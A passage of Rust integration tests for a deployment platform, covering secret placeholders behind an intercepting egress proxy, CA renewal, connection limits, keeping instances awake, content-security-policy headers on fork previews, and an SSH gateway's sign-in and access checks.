        Ok(Some(apps_control::integrations::Intercept { ca_pem: format!("-----BEGIN CERTIFICATE-----\n{ca}\n-----END CERTIFICATE-----"), expires_at: code_sql::now_ms() + 86_400_000, interception: Arc::new(FakeInterception::new(ca)) }))
    }
    async fn end_intercept(&self, project: &str, env: &str) -> anyhow::Result<()> {
        self.0.lock().push(format!("end {project}/{env}"));
        Ok(())
    }
}

/// Keys a closed environment uses without seeing them (roll secrets' placeholders): its
/// instances get the placeholder, never the value, and trust the interception CA (with the host's
/// roots, the four variables runtimes read), and its egress proxies swap it; an open environment
/// gets the value. Its services share one network and proxy, so one CA: a renewal switches the
/// proxy only once the running ones trust both, and its placeholders end only once none runs what
/// was deployed closed, or the environment is deleted.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_closed_environment_uses_its_keys_without_seeing_them() {
    let vault = Arc::new(FakeVault(Default::default(), Mutex::new("FAKECA".into())));
    let v2 = vault.clone();
    let w = world_full(|_| {}, false, move |d| d.secrets = v2).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments");
    // The live deployment's running instance (a loaded machine reports a deploy active a moment
    // before its template and instance are in place: waited for, two seconds at most).
    async fn live_spec(w: &World, id: &str, env: &str) -> apps_control::runtime::InstanceSpec {
        for _ in 0..200 {
            if let Some(tpl) = w.apps.live(id, env).template()
                && let Some(name) = w.fake.instances(id).into_iter().find(|(_, d, s)| *d == tpl.deployment && *s == FakeState::Running).map(|(n, ..)| n)
            {
                return w.fake.spec(&name).unwrap();
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        panic!("no running instance of {env}'s live deployment");
    }
    let open = live_spec(&w, &id, "production").await;
    assert!(open.vars.iter().any(|(k, v)| k == "STRIPE_KEY" && v == "sk_live_real"), "open: the value");
    // Closed by Ada: the placeholders are made by her (roll secrets swaps them while she may
    // reveal there).
    let close = |svc: &str| {
        let mut req = Request::builder().method("PUT").uri(format!("/v1/apps/services/{svc}/environments/staging")).header("content-type", "application/json").body(Body::from(json!({"egress": {"mode": "roll", "hosts": ["api.stripe.com"]}}).to_string())).unwrap();
        req.extensions_mut().insert(roll_auth::SignedIn { user: "usr_ada".into(), handle: "ada".into(), admin: true, code_owner: None, session: "ses_1".into() });
        let api = w.api.clone();
        async move { api.oneshot(req).await.unwrap().status() }
    };
    assert!(close(&id).await.is_success());
    let (_, d) = call(&w.api, "POST", &format!("{base}/staging/deploys"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "staging", d["id"].as_str().unwrap()).await["status"], "active");
    let closed = live_spec(&w, &id, "staging").await;
    let var = |k: &str| closed.vars.iter().find(|(n, _)| n == k).map(|(_, v)| v.clone());
    assert!(var("STRIPE_KEY").is_some_and(|v| v.starts_with("rlph_placeholder")), "closed: a placeholder, never the value");
    assert!(vault.0.lock().contains(&"closed by usr_ada".to_string()), "{:?}", vault.0.lock());
    // Placeholders are made for instances only: reading the environment makes none, and a closed
    // deploy doesn't read as needing another (each one made is new text; its binding decides).
    let minted = || vault.0.lock().iter().filter(|l| l.starts_with("minted")).count();
    let before = minted();
    let (_, e) = call(&w.api, "GET", &format!("{base}/staging"), None).await;
    call(&w.api, "GET", &format!("{base}/staging/variables"), None).await;
    assert_eq!((minted(), &e["needs_deploy"]), (before, &json!(false)), "{e}");
    // Naming another maker is the operator's (roll previews' rules' maker), nobody else's.
    let put = |ext: Option<roll_auth::SignedIn>, operator: bool| {
        let mut req = Request::builder().method("PUT").uri(format!("{base}/staging")).header("content-type", "application/json").body(Body::from(json!({"egress": {"mode": "roll", "hosts": ["api.stripe.com"]}, "closed_by": "usr_rules"}).to_string())).unwrap();
        if let Some(u) = ext {
            req.extensions_mut().insert(u);
        }
        if operator {
            req.extensions_mut().insert(roll_auth::Operator);
        }
        let api = w.api.clone();
        async move { api.oneshot(req).await.unwrap().status() }
    };
    assert_eq!(put(Some(roll_auth::SignedIn { user: "usr_ada".into(), handle: "ada".into(), admin: false, code_owner: None, session: "ses_1".into() }), false).await, StatusCode::FORBIDDEN);
    // No one at all on a locked daemon (an open one's caller is the operator: `AppsConfig::open`).
    assert_eq!(put(None, false).await, StatusCode::FORBIDDEN);
    // Nor a token, even one the operator made (it carries the operator marker beside its grant).
    let scope: roll_auth::scope::Scope = serde_json::from_value(json!([{"product": "apps", "resources": "*", "actions": {"admin": "allow"}}])).unwrap();
    let grant = roll_auth::Grant { id: "tok_ci".into(), name: "ci".into(), kind: roll_auth::GrantKind::Token, scope: Arc::new(scope), user: None, ask_otherwise: false, consented: false };
    let mut req = Request::builder().method("PUT").uri(format!("{base}/staging")).header("content-type", "application/json").body(Body::from(json!({"closed_by": "usr_admin"}).to_string())).unwrap();
    req.extensions_mut().insert(grant);
    req.extensions_mut().insert(roll_auth::Operator);
    assert_eq!(w.api.clone().oneshot(req).await.unwrap().status(), StatusCode::FORBIDDEN, "an operator-made token names no maker");
    assert!(put(None, true).await.is_success());
    let (_, d) = call(&w.api, "POST", &format!("{base}/staging/deploys"), Some(json!({}))).await;
    settled(&w, &id, "staging", d["id"].as_str().unwrap()).await;
    assert!(vault.0.lock().contains(&"closed by usr_rules".to_string()), "{:?}", vault.0.lock());
    assert_eq!(call(&w.api, "GET", &format!("{base}/staging"), None).await.1["closed_by"], "usr_rules", "the environment says who");
    assert!(!closed.vars.iter().any(|(_, v)| v.contains("sk_live_real")));
    for k in ["NODE_EXTRA_CA_CERTS", "SSL_CERT_FILE", "REQUESTS_CA_BUNDLE", "CURL_CA_BUNDLE"] {
        assert_eq!(var(k).as_deref(), Some(apps_control::deploy::INTERCEPT_CA), "{k}");
    }
    assert!(closed.files.iter().any(|(p, c)| p == apps_control::deploy::INTERCEPT_CA && c.contains("FAKECA")), "the CA in its trust bundle");
    let network = apps_control::closed_network_name(&w.project, "staging");
    assert_eq!(w.fake.intercepted.lock().get(&network).copied(), Some(true), "its proxies intercept");
    // Its sandboxes reach nothing but roll either: on its network, never one of their own.
    assert_eq!(call(&w.api, "POST", &format!("{base}/staging/sandboxes"), Some(json!({"network": "none"}))).await.0, StatusCode::BAD_REQUEST);
    let (st, sb) = call(&w.api, "POST", &format!("{base}/staging/sandboxes"), None).await;
    assert_eq!((st, sb["network"].as_str()), (StatusCode::CREATED, Some("environment")), "{sb}");
    let sbx = w.fake.instances(&id).into_iter().map(|(n, _, _)| n).find(|n| n.contains("-sbx-")).unwrap();
    assert_eq!(w.fake.spec(&sbx).map(|s| (s.network, s.closed)), Some((Some(network.clone()), true)));
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/staging/sandboxes/{}", sb["id"].as_str().unwrap()), None).await.0, StatusCode::NO_CONTENT);
    // What its interception did, on the environment (roll previews' sheet).
    let (_, e) = call(&w.api, "GET", &format!("{base}/staging"), None).await;
    assert_eq!((e["intercepted"]["requests"].as_u64(), e["intercepted"]["swapped"].as_u64()), (Some(3), Some(2)), "{e}");
    // Another closed service on its network (one proxy, so one CA), asleep.
    let (web, _) = image_service(&w, "web", json!({"port": 80})).await;
    let web = web["id"].as_str().unwrap().to_string();
    assert!(close(&web).await.is_success());
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{web}/environments/staging/deploys"), Some(json!({}))).await;
    assert_eq!(settled(&w, &web, "staging", d["id"].as_str().unwrap()).await["status"], "active");
    // Asleep and staying so: on a loaded host its deploy can still start one after it settled.
    for _ in 0..40 {
        w.apps.live(&web, "staging").sleep().await;
        tokio::time::sleep(Duration::from_millis(50)).await;
        if w.apps.live(&web, "staging").awake() == 0 {
            break;
        }
    }
    assert_eq!(w.apps.live(&web, "staging").awake(), 0);
    let web_was = call(&w.api, "GET", &format!("/v1/apps/services/{web}/environments/staging"), None).await.1["active"]["id"].clone();
    let serves = |ca: &str| w.fake.interceptions.lock().get(&network).is_some_and(|i| i.covers(&format!("ca:{ca}")));
    assert!(serves("FAKECA"));
    // The CA renewed: the running service moves to the same image trusting both CAs, and the proxy
    // switches once that's live, never before (the running ones would fail); the sleeping one's
    // template is made again trusting both, nothing deployed or started.
    let was = e["active"]["id"].clone();
    *vault.1.lock() = "FAKECA2".into();
    w.apps.cron_pass(code_sql::now_ms() + 61_000).await;
    let e = get_until(&w.api, &format!("{base}/staging"), |e| e["active"]["id"] != was && e["active"]["id"].is_string()).await;
    let moved = live_spec(&w, &id, "staging").await;
    let bundle = moved.files.iter().find(|(p, _)| p == apps_control::deploy::INTERCEPT_CA).map(|(_, c)| c.clone()).unwrap_or_default();
    assert!(bundle.contains("FAKECA\n") && bundle.contains("FAKECA2"), "both CAs: {e}");
    for _ in 0..200 {
        if serves("FAKECA2") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(serves("FAKECA2"));
    let template = |id: &str| w.apps.live(id, "staging").template().unwrap().spec.files.iter().find(|(p, _)| p == apps_control::deploy::INTERCEPT_CA).map(|(_, c)| c.clone()).unwrap_or_default();
    for _ in 0..250 {
        if template(&web).contains("FAKECA2") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(template(&web).contains("FAKECA\n") && template(&web).contains("FAKECA2"), "{}", template(&web));
    assert_eq!((call(&w.api, "GET", &format!("/v1/apps/services/{web}/environments/staging"), None).await.1["active"]["id"].clone(), w.apps.live(&web, "staging").awake()), (web_was, 0), "no deploy");
    // Both opened; web redeploys open, the other still runs what was deployed closed: its
    // placeholders stay until that one is open too.
    for svc in [&id, &web] {
        assert!(call(&w.api, "PUT", &format!("/v1/apps/services/{svc}/environments/staging"), Some(json!({"egress": {"mode": "open"}}))).await.0.is_success());
    }
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{web}/environments/staging/deploys"), Some(json!({}))).await;
    settled(&w, &web, "staging", d["id"].as_str().unwrap()).await;
    let ended = || vault.0.lock().iter().any(|l| l.starts_with("end "));
    w.apps.cron_pass(code_sql::now_ms() + 30 * 60_000).await;
    assert!(!ended(), "api still uses them: {:?}", vault.0.lock());
    let (_, d) = call(&w.api, "POST", &format!("{base}/staging/deploys"), Some(json!({}))).await;
    settled(&w, &id, "staging", d["id"].as_str().unwrap()).await;
    // (Its closed instances still draining keep them until they're gone: checked each minute.)
    for i in 0..100 {
        w.apps.cron_pass(code_sql::now_ms() + (60 + i) * 61_000).await;
        if ended() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(ended(), "{:?}", vault.0.lock());
    // Deleting the environment ends them too.
    vault.0.lock().clear();
    for svc in [&web, &id] {
        assert!(call(&w.api, "DELETE", &format!("/v1/apps/services/{svc}/environments/staging"), None).await.0.is_success());
    }
    assert!(vault.0.lock().contains(&format!("end {}/staging", w.project)), "{:?}", vault.0.lock());
}

/// A closed network's code chooses how often it connects to a host its keys are bound to: at
/// most 16 of those connections are served at once (the rest closed at once, and counted as
/// refused), and the host's leaf is made once, however many race for it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_closed_networks_intercepted_connections_are_bounded() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let dir = tempfile::tempdir().unwrap();
    let proxies = apps_control::runtime::egress::Proxies::new(dir.path().to_path_buf(), false);
    let i = Arc::new(FakeInterception::new("CA".into()));
    proxies.set_interception("net", Some(i.clone()));
    let sock = proxies.socket_dir(&proxies.serve("net", &["api.stripe.com".to_string()], true).unwrap()).join("s.sock");
    // Each says CONNECT, then sends nothing: one served waits for its TLS handshake, holding its
    // place.
    let conns = (0..40).map(|_| {
        let sock = sock.clone();
        tokio::spawn(async move {
            let mut c = tokio::net::UnixStream::connect(&sock).await.unwrap();
            c.write_all(b"CONNECT api.stripe.com:443 HTTP/1.1\r\nhost: api.stripe.com:443\r\n\r\n").await.unwrap();
            let mut head = [0u8; 39];
            c.read_exact(&mut head).await.unwrap();
            assert!(head.starts_with(b"HTTP/1.1 200"), "{:?}", String::from_utf8_lossy(&head));
            // Closed (EOF) or held past a few seconds.
            let closed = matches!(tokio::time::timeout(Duration::from_secs(3), c.read(&mut [0u8; 1])).await, Ok(Ok(0) | Err(_)));
            (closed, c)
        })
    });
    let conns: Vec<_> = conns.collect();
    let mut held = Vec::new();
    let mut closed = 0;
    for c in conns {
        let (was_closed, c) = c.await.unwrap();
        if was_closed {
            closed += 1;
        } else {
            held.push(c);
        }
    }
    assert_eq!((held.len(), closed), (16, 24));
    assert_eq!(i.1.load(Ordering::SeqCst), 16, "only the ones served were asked about");
    assert_eq!(i.2.load(Ordering::SeqCst), 1, "one leaf for the host");
    let refused = proxies.intercepted("net").unwrap().refused;
    assert!(!refused.is_empty() && refused.iter().all(|r| r.contains("more than 16 intercepted connections at once")), "{refused:?}");
}

/// Work after an answer (Vercel's `waitUntil`): an instance that asks at `ROLL_AWAKE_URL` isn't
/// put to sleep while the hold lasts, and is once it ends; another instance's name or a wrong
/// token holds nothing. With `busy_cpu` (Railway's), one working on its own is held without
/// asking.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_instance_held_awake_isnt_put_to_sleep() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "suspend_after_s": 0, "sleep_after_s": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_ECHO": "ROLL_AWAKE_URL,ROLL_INSTANCE"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let (_, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    let url = body["vars"]["ROLL_AWAKE_URL"].as_str().unwrap_or_else(|| panic!("{body}")).trim_start_matches("http://127.0.0.1:7070").to_string();
    let instance = body["vars"]["ROLL_INSTANCE"].as_str().unwrap().to_string();
    let post = |p: String| {
        let public = w.public.clone();
        async move { public.oneshot(Request::builder().method("POST").uri(p).body(Body::empty()).unwrap()).await.unwrap().status() }
    };
    assert_eq!(post(format!("{url}?instance={instance}&for=3")).await, StatusCode::OK);
    assert_eq!(post(format!("{url}?instance=not-one&for=3")).await, StatusCode::NOT_FOUND);
    assert_eq!(post(format!("{url}x?instance={instance}")).await, StatusCode::NOT_FOUND);
    let live = w.apps.live(&id, "production");
    let running = || w.fake.instances(&id).iter().any(|(n, _, st)| *n == instance && *st == FakeState::Running);
    // Idle past sleep_after, but held: still running.
    tokio::time::sleep(Duration::from_millis(1500)).await;
    live.tick().await;
    assert!(running(), "held awake");
    // The hold ends: the next pass puts it to sleep.
    for _ in 0..100 {
        live.tick().await;
        if !running() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(!running(), "asleep once the hold ended");
    // Over busy_cpu, idle past sleep_after: held, and said.
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"busy_cpu": 50}}))).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let (_, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    let live = w.apps.live(&id, "production");
    let up = body["vars"]["ROLL_INSTANCE"].as_str().unwrap_or_else(|| panic!("{body}")).to_string();
    w.fake.set_busy(&up, 0.9);
    live.tick().await;
    tokio::time::sleep(Duration::from_millis(1500)).await;
    live.tick().await;
    live.tick().await;
    assert!(w.fake.instances(&id).iter().any(|(n, _, st)| *n == up && *st == FakeState::Running), "busy, so awake");
    let (_, log) = call(&w.api, "GET", &format!("{base}/logs"), None).await;
    assert!(log.to_string().contains(&format!("{up} kept awake: CPU at")), "{log}");
    let (st, _) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"busy_cpu": 101}}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
}

/// A fork's preview (an ephemeral environment built closed) gets roll previews' fork policy on
/// its pages beside their own: its own origins are the preview's environments across the
/// project's services, so a page can't send what it shows a reviewer elsewhere. Production, and
/// a preview that isn't closed, get none. A preview's app's own words (errors, logs) are marked
/// from outside for roll MCP's lockdown.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_forks_preview_pages_load_only_from_the_preview() {
    let w = world().await;
    w.code.push("f0f0f0f0f0f0", "site", &[("package.json", r#"{"name":"site","scripts":{"build":"vite build"},"devDependencies":{"vite":"5.0.0"}}"#)]);
    let (_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let (api, _) = image_service(&w, "api", json!({"port": 80})).await;
    let api = api["id"].as_str().unwrap().to_string();
    let page = |host: String| {
        let public = w.public.clone();
        async move {
            let mut last = None;
            for _ in 0..100 {
                let r = public.clone().oneshot(Request::get("/index.html").header("host", &host).body(Body::empty()).unwrap()).await.unwrap();
                if r.status() == StatusCode::OK {
                    last = Some(r.headers().get_all("content-security-policy").iter().map(|v| v.to_str().unwrap_or("").to_string()).collect::<Vec<_>>());
                    break;
                }
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
            last.expect("the page answers")
        }
    };
    assert!(page(host(&svc["environments"][0]["url"])).await.is_empty(), "production: none");
    // The preview: both services have it, built closed.
    for sid in [&id, &api] {
        let env = format!("/v1/apps/services/{sid}/environments/pv-7");
        let (st, e) = call(&w.api, "PUT", &env, Some(json!({"ephemeral": true, "egress": {"mode": "roll"}}))).await;
        assert!(st.is_success(), "{e}");
    }
    let env = format!("/v1/apps/services/{id}/environments/pv-7");
    let (_, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"closed": true}))).await;
    settled(&w, &id, "pv-7", d["id"].as_str().unwrap()).await;
    let url = |sid: &str| {
        let api = w.api.clone();
        let path = format!("/v1/apps/services/{sid}/environments/pv-7");
        async move { call(&api, "GET", &path, None).await.1["url"].as_str().unwrap_or_default().split_once("://").map(|(_, r)| r.to_string()).unwrap_or_default() }
    };
    let (mine, theirs) = (url(&id).await, url(&api).await);
    let csp = page(mine.split(':').next().unwrap_or_default().to_string()).await;
    assert_eq!(csp.len(), 1, "{csp:?}");
    assert!(csp[0].starts_with("default-src 'self' ") && csp[0].contains(&mine) && csp[0].contains(&theirs) && csp[0].contains("form-action 'self'") && csp[0].ends_with("base-uri 'self'"), "{csp:?}");
    // What a preview's app wrote is marked from outside, for roll MCP's lockdown; production's isn't.
    let (_, errors) = call(&w.api, "GET", &format!("{env}/errors"), None).await;
    assert_eq!(errors["outside"], true, "{errors}");
    let (_, errors) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/errors"), None).await;
    assert!(errors.get("outside").is_none(), "{errors}");
    let r = w.api.clone().oneshot(Request::get(format!("{env}/logs?tail=5")).body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(r.headers().get("x-roll-outside").and_then(|v| v.to_str().ok()), Some("true"));
    let (_, ev) = call(&w.api, "GET", "/v1/apps/events?after=0", None).await;
    let of = |env: &str| ev["events"].as_array().unwrap().iter().filter(|e| e["service"] == id.as_str() && e["environment"] == env).map(|e| e["outside"] == true).collect::<Vec<_>>();
    assert!(!of("pv-7").is_empty() && of("pv-7").iter().all(|o| *o) && of("production").iter().all(|o| !o), "{ev}");
}

/// Plain SSH (docs/apps/README.md, "Plain SSH, scp and rsync"): a person's own SSH client, signed
/// in with a key on their account and naming the environment by its slug, runs a command in its
/// instance (stdout, stdin to its end, stderr and the exit status), through the gate as that
/// person. A key that's nobody's doesn't sign in; someone the gate doesn't let open a shell is
/// told so and runs nothing; port forwarding is refused either way. Each session is audited,
/// never with its command. Signing in: a key tried after a refused one counts no failure, keys
/// probed one by one end the connection at the seventh, a key removed ends the connection it
/// signed in, and a balancer's connections need a PROXY v2 header whose client is the address
/// used. A security key signs in only with a touch. A client's signal reaches the command, a
/// closed session hangs its command up, one person takes at most 4 of an environment's shell
/// places, and a person cut off has what they opened before it end, on every node.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn plain_ssh_runs_commands_in_an_instance_as_the_person() {
    use russh::ChannelMsg;
    use russh::keys::{HashAlg, PrivateKey, PrivateKeyWithHashAlg};
    struct People;
    impl roll_auth::Sessions for People {
        fn cookie(&self) -> &str {
            "roll_session"
        }
        fn resolve<'a>(&'a self, _: &'a str) -> roll_auth::BoxFuture<'a, Result<Option<roll_auth::Session>, String>> {
            Box::pin(async { Ok(None) })
        }
        // Ada may use roll apps (an admin); Mallory may not.
        fn person<'a>(&'a self, user: &'a str) -> roll_auth::BoxFuture<'a, Result<Option<roll_auth::SignedIn>, String>> {
            let p = |admin| roll_auth::SignedIn { user: user.into(), handle: user.into(), admin, code_owner: None, session: String::new() };
            Box::pin(async move { Ok(match user { "usr_ada" => Some(p(true)), "usr_mallory" => Some(p(false)), _ => None }) })
        }
    }
    /// Keys on people's accounts by fingerprint, the failed sign-ins counted, the addresses
    /// asked about, and whether lookups fail (the accounts' database down).
    struct Keys(Mutex<BTreeMap<String, String>>, Mutex<u32>, Mutex<Vec<std::net::IpAddr>>, std::sync::atomic::AtomicBool);
    #[async_trait]
    impl apps_control::integrations::SshKeys for Keys {
        async fn person(&self, fingerprint: &str, _used: bool) -> anyhow::Result<Option<String>> {
            anyhow::ensure!(!self.3.load(Ordering::SeqCst), "the accounts' database is down");
            Ok(self.0.lock().get(fingerprint).cloned())
        }
        async fn failed(&self, _ip: std::net::IpAddr) -> bool {
            *self.1.lock() += 1;
            true
        }
        async fn allowed(&self, ip: std::net::IpAddr) -> bool {
            self.2.lock().push(ip);
            true
        }
    }
    /// A signer for keys offered and never signed with (a probe).
    struct NoSign;
    #[derive(Debug)]
    struct Unsigned;
    impl From<russh::SendError> for Unsigned {
        fn from(_: russh::SendError) -> Self {
            Unsigned
        }
    }
    impl russh::Signer for NoSign {
        type Error = Unsigned;
        async fn auth_sign(&mut self, _: &russh::keys::agent::AgentIdentity, _: Option<HashAlg>, _: Vec<u8>) -> Result<Vec<u8>, Unsigned> {
            Err(Unsigned)
        }
    }
    /// A software security key: it signs as PROTOCOL.u2f says, `SHA-256(application) ‖ flags ‖
    /// counter ‖ SHA-256(data)`, with these flags (0x01: touched).
    struct SoftSk(russh::keys::ssh_key::private::Ed25519Keypair, u8);
    impl russh::Signer for SoftSk {
        type Error = Unsigned;
        async fn auth_sign(&mut self, _: &russh::keys::agent::AgentIdentity, _: Option<HashAlg>, mut data: Vec<u8>) -> Result<Vec<u8>, Unsigned> {
            use russh::keys::signature::Signer as _;
            use sha2::Digest as _;
            let string = |out: &mut Vec<u8>, b: &[u8]| {
                out.extend_from_slice(&(b.len() as u32).to_be_bytes());
                out.extend_from_slice(b);
            };
            let trailer = [[self.1].as_slice(), &7u32.to_be_bytes()].concat();
            let signed = [sha2::Sha256::digest(b"ssh:").as_slice(), &trailer, &sha2::Sha256::digest(&data)].concat();
            let sig: russh::keys::ssh_key::Signature = self.0.try_sign(&signed).map_err(|_| Unsigned)?;
            let mut blob = Vec::new();
            string(&mut blob, b"sk-ssh-ed25519@openssh.com");
            string(&mut blob, sig.as_bytes());
            blob.extend_from_slice(&trailer);
            string(&mut data, &blob);
            Ok(data)
        }
    }
    struct Client;
    impl russh::client::Handler for Client {
        type Error = russh::Error;
        async fn check_server_key(&mut self, _: &russh::keys::PublicKeyOrCertificate) -> Result<bool, Self::Error> {
            Ok(true)
        }
    }
    let key = |n: u8| Arc::new(PrivateKey::from(russh::keys::ssh_key::private::Ed25519Keypair::from_seed(&[n; 32])));
    let (ada, mallory, nobody) = (key(1), key(2), key(3));
    let fp = |k: &PrivateKey| k.public_key().fingerprint(HashAlg::Sha256).to_string();
    let keys = Arc::new(Keys(Mutex::new(BTreeMap::from([(fp(&ada), "usr_ada".to_string()), (fp(&mallory), "usr_mallory".to_string())])), Mutex::new(0), Mutex::new(Vec::new()), Default::default()));

    let w = world().await;
    let gate = roll_auth::Gate::with_sessions(Some(roll_auth::AdminToken::new("an-operator-token-of-32-characters").unwrap()), Vec::new(), Arc::new(People), roll_auth::Origins::List(Vec::new()), "http://127.0.0.1:1");
    w.apps.set_gated(w.api.clone().layer(axum::middleware::from_fn_with_state(gate, roll_auth::check)));
    w.apps.set_ssh_keys(keys.clone());
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let slug = host(&svc["environments"][0]["url"]).split('.').next().unwrap().to_string();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(w.apps.clone().serve_ssh(listener, Vec::new()));
    // The host key it serves is the one `GET /v1/apps/ssh` shows to pin.
    let (_, info) = call(&w.api, "GET", "/v1/apps/ssh", None).await;
    assert!(info["host_key"].as_str().is_some_and(|k| k.starts_with("ssh-ed25519 ")) && info["fingerprint"].as_str().is_some_and(|f| f.starts_with("SHA256:")), "{info}");

    let connect = |k: Arc<PrivateKey>, user: String| async move {
        let mut h = russh::client::connect(Arc::new(russh::client::Config::default()), addr, Client).await.unwrap();
        let ok = h.authenticate_publickey(user, PrivateKeyWithHashAlg::new(k, None)).await.unwrap().success();
        (h, ok)
    };
    /// `command` on a session of its own: its stdout, its stderr and its exit status.
    async fn run(h: &russh::client::Handle<Client>, command: &str, stdin: Option<&[u8]>) -> (String, String, Option<u32>) {
        let (out, err, code) = run_bytes(h, command, stdin.map(<[u8]>::to_vec)).await;
        (String::from_utf8_lossy(&out).to_string(), err, code)
    }
    /// The same, its stdin written while its stdout is read (as `ssh host cmd < in > out` does).
    async fn run_bytes(h: &russh::client::Handle<Client>, command: &str, stdin: Option<Vec<u8>>) -> (Vec<u8>, String, Option<u32>) {
        let ch = h.channel_open_session().await.unwrap();
        ch.exec(true, command).await.unwrap();
        let (mut ch, writer) = ch.split();
        if let Some(input) = stdin {
            tokio::spawn(async move {
                writer.data(&input[..]).await.unwrap();
                writer.eof().await.unwrap();
                writer
            });
        }
        let (mut out, mut err, mut code) = (Vec::new(), Vec::new(), None);
        while let Some(m) = tokio::time::timeout(Duration::from_secs(20), ch.wait()).await.expect("the session went quiet") {
            match m {
                ChannelMsg::Data { data } => out.extend_from_slice(&data),
                ChannelMsg::ExtendedData { data, ext: 1 } => err.extend_from_slice(&data),
                ChannelMsg::ExitStatus { exit_status } => code = Some(exit_status),
                ChannelMsg::Close => break,
                _ => {}
            }
        }
        (out, String::from_utf8_lossy(&err).to_string(), code)
    }

    // Ada: a command, one reading its stdin to the end, one that fails.
    let (h, ok) = connect(ada.clone(), slug.clone()).await;
    assert!(ok, "a registered key signs in");
    assert_eq!(run(&h, "echo hello there", None).await, ("hello there\n".to_string(), String::new(), Some(0)));
    assert_eq!(run(&h, "cat", Some(&b"bytes in, bytes out"[..])).await, ("bytes in, bytes out".to_string(), String::new(), Some(0)));
    // Lots in and lots out at once (`ssh host cat < big > copy`): neither side waits on the other.
    let big: Vec<u8> = (0..24u32 << 20).map(|i| (i % 251) as u8).collect();
    let (out, err, code) = run_bytes(&h, "cat", Some(big.clone())).await;
    assert!(out == big && code == Some(0), "{} of {} bytes back, {code:?}: {err}", out.len(), big.len());
    let (out, err, code) = run(&h, "nosuch", None).await;
    assert_eq!((out.as_str(), code), ("", Some(127)), "{err}");
    assert!(err.contains("nosuch: not found"), "{err}");
    // Never port forwarding, either way.
    assert!(h.channel_open_direct_tcpip("127.0.0.1", 80, "127.0.0.1", 40000).await.is_err());
    assert!(h.tcpip_forward("127.0.0.1", 0).await.is_err());

    // A key that's nobody's doesn't sign in, and counts against the address once its connection
    // ends.
    let (_, ok) = connect(nobody.clone(), slug.clone()).await;
    assert!(!ok);
    for _ in 0..100 {
        if *keys.1.lock() >= 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(*keys.1.lock() >= 1);

    // Mallory signs in with her key, but the gate doesn't let her open a shell: told, nothing runs.
    let (h, ok) = connect(mallory, format!("{id}.production")).await;
    assert!(ok);
    let before = w.fake.commands_run.lock().len();
    let (out, err, code) = run(&h, "echo mine now", None).await;
    assert_eq!((out.as_str(), code), ("", Some(1)), "{err}");
    assert!(err.starts_with("roll: "), "{err}");
    assert_eq!(w.fake.commands_run.lock().len(), before);
    // A name that's nothing reads as one she can't reach.
    let (h, _) = connect(ada.clone(), "no-such-slug".into()).await;
    let (_, err, code) = run(&h, "echo hi", None).await;
    assert!(err.contains("no environment no-such-slug that you can reach") && code == Some(1), "{err}");

    // Ada's sessions are in the service's trail: who, the instance, the bytes; never the command.
    let trail = get_until(&w.api, &format!("/v1/apps/services/{id}/activity"), |a| a.as_array().is_some_and(|a| a.iter().filter(|e| e["kind"] == "audit.exec.session").count() >= 3)).await;
    let ran: Vec<&Value> = trail.as_array().unwrap().iter().filter(|e| e["kind"] == "audit.exec.session").collect();
    assert!(ran.iter().all(|e| e["data"]["actor"] == "usr_ada" && e["data"]["instance"].as_str().is_some_and(|i| i.starts_with("roll-apps-"))), "{trail}");
    assert!(ran.iter().any(|e| e["data"]["bytes_in"] == 19 && e["data"]["bytes_out"] == 19 && e["data"]["exit"] == 0), "{trail}");
    assert!(!trail.to_string().contains("hello there") && !trail.to_string().contains("nosuch"), "{trail}");
